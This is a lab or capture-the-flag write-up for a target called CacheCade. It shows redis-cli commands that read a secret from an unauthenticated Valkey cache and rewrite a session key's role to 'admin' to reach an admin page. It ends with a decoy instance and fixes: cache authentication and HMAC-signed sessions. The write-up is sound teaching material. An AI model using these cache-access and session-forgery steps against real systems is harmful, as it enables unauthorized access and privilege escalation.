# CacheCade: session cache — writeup

**Spoilers.** Unlocked after a solve or by an instructor.

## 1. The cache answers anyone (`cache-secret`)

The Access tab gives a TCP port for `cache`. Version scanning (`nmap -sV`) or simply trying it shows a
Redis-protocol server. It is Valkey, the BSD-licensed fork of Redis, so `redis-cli` works, and it has no
password (`requirepass` unset, protected mode off):

```
redis-cli -h 127.0.0.1 -p <port>          # from the attack box: redis-cli -h cache
> PING
PONG
> SCAN 0 COUNT 100
> GET cachecade:dev:note
"Parking the dev secret here until the vault migration lands. Do not ship. - Fenna B."
> GET cachecade:dev:secret
"IAV{...}"
```

`INFO server` tells you what it really is:

```
redis_version:7.2.4        # a fixed compatibility value every Valkey release reports
server_name:valkey
valkey_version:9.1.3
```

A scanner that reads only `redis_version` sees "Redis 7.2.4" and may map old Redis CVEs onto it
(CVE-2025-49844 and friends). Valkey 9.1.3 has those fixes, so such a match is at best a *possible*, and
anything more confident is a false positive.

## 2. Sessions are just keys (`admin-session`)

Sign in to the dashboard as the advertised guest (`guest` / `insert-coin`). Your browser gets a
`cc_session` cookie, and the cache now holds a matching key:

```
> GET session:<your cc_session value>
"{\"user\": \"guest\", \"name\": \"Guest Player\", \"role\": \"viewer\"}"
```

The dashboard reads this JSON on every request and trusts it. Rewrite it:

```
> SET session:<your cc_session value> "{\"user\": \"guest\", \"name\": \"Guest Player\", \"role\": \"admin\"}" KEEPTTL
```

Reload `/admin`: you are now the floor manager, and the page shows the flag. (Creating a brand-new
`session:<anything>` key and setting the cookie to match works too.)

## The decoy

`metrics` runs the same image and Valkey version, but with `requirepass` set: unauthenticated commands get
`NOAUTH Authentication required.` Reporting "Redis without authentication" there is a false positive.

## Fix (the patched control)

- **Authenticate the cache**: `requirepass` (or ACL users), and keep it off any network clients don't need.
- **Don't trust what the session store says**: the patched dashboard signs each session value with an HMAC
  key that only it knows and ignores any session whose signature doesn't verify. Even someone who can write
  to the store can't mint a valid admin session.
